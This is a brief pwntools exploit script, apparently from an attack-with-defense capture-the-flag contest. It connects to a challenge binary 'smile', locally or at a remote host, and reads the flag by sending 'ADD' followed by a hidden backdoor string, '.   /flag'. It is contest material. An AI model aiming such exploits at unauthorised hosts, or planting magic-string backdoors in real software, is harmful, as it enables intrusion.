#!/usr/bin/env python3
# smile / AWDU —— 后门：ADD 之后输入 ".  /flag"（点 + 三个空格 + /flag）
import os
from pwn import *

os.environ['LD_LIBRARY_PATH'] = '../lib'      # 本地复现需要，glibc 版本不低于 24
context.log_level = 'debug'
context.arch = 'amd64'

BIN = './smile'


def start(host=None, port=None):
    if host:
        return remote(host, port)
    return process(BIN)


def main(host=None, port=None):
    p = start(host, port)
    p.recvuntil(b'>>> ')
    p.sendline(b'ADD')
    p.sendline(b'.  /flag')          # 后门：'.' + 三个空格 + '/flag'
    p.interactive()


if __name__ == '__main__':
    import sys
    if len(sys.argv) > 2:
        main(sys.argv[1], int(sys.argv[2]))
    else:
        main()
